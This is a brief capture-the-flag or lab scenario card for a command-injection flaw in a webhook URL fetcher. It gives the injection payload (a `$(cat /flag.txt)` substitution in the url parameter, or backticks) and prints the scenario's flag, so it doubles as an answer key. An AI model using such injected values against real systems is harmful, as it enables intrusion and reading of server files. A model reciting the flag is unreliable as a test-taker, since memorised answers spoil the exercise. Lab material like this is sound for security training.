# Scenario 071 — Command injection in webhook URL fetcher

**Port:** 8071 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** CMDI-CURL

`/fetch?url=$(cat /flag.txt)` or backtick injection.

## Flag
`FLAG{b054a6df18c6091e4c63a00ba325c81f}`
